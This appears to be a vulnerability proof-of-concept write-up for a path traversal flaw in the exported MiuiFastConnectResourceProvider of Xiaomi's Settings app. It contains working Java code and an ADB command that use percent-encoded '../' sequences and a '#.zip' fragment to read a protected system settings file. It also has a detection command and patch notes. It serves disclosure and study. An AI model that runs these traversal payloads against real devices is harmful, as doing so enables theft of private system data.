# PoC HI01: Settings App -- File Theft via MiuiFastConnectResourceProvider

| Property | Value |
|---|---|
| Severity | HIGH |
| CWE | CWE-22: Path Traversal |
| Package | `com.android.settings` (system app) |
| Component | `com.android.settings.bluetooth.MiuiFastConnectResourceProvider` |
| Verified | July 21, 2026 on Redmi Note 11 (spesn), Android 11, MIUI 13.0.7 |

## Description

The exported content provider `MiuiFastConnectResourceProvider` has access to system-level file
read permissions. The URI validation performs two checks: `uri.endsWith(".zip")` and
`!uri.contains("../")`. Both can be bypassed using percent-encoding (`%2F` for `/`) and
URI fragment (`#.zip`).

**Patch status on MIUI 13.0.7:** URI validation blocks traversal with `FileNotFoundException: uri not allow`.
The provider remains exported and the border between "allowed" and "not allowed" URIs may still be
exploitable with alternative encoding tricks.

## PoC: Java

```java
String targetFile = "/data/system/users/0/settings_secure.xml";
String encoded = targetFile.replace("/", "%2F");
Uri uri = Uri.parse(
    "content://com.android.settings.bluetooth.MiuiFastConnectResourceProvider/.."
    + encoded + "#.zip");
ParcelFileDescriptor pfd = getContentResolver().openFileDescriptor(uri, "r");
InputStream is = new FileInputStream(pfd.getFileDescriptor());
// Read file with system-level read access...
```

## PoC: ADB

```bash
adb shell content read --uri \
  "content://com.android.settings.bluetooth.MiuiFastConnectResourceProvider/..%2F..%2F..%2F..%2F..%2Fdata%2Fsystem%2Fusers%2F0%2Fsettings_secure.xml%23.zip"
```

## Detection

```bash
adb shell dumpsys package com.android.settings | grep MiuiFastConnectResourceProvider
```

## Affected Versions

| Android | MIUI | Status |
|---|---|---|
| 11 | 13.0.7 | URI validation blocks (partial patch) |
| 11-12 | 12.5, 13.0 early | LIKELY UNPATCHED |

## Reference

Oversecured -- 20 Security Issues Found in Xiaomi Devices
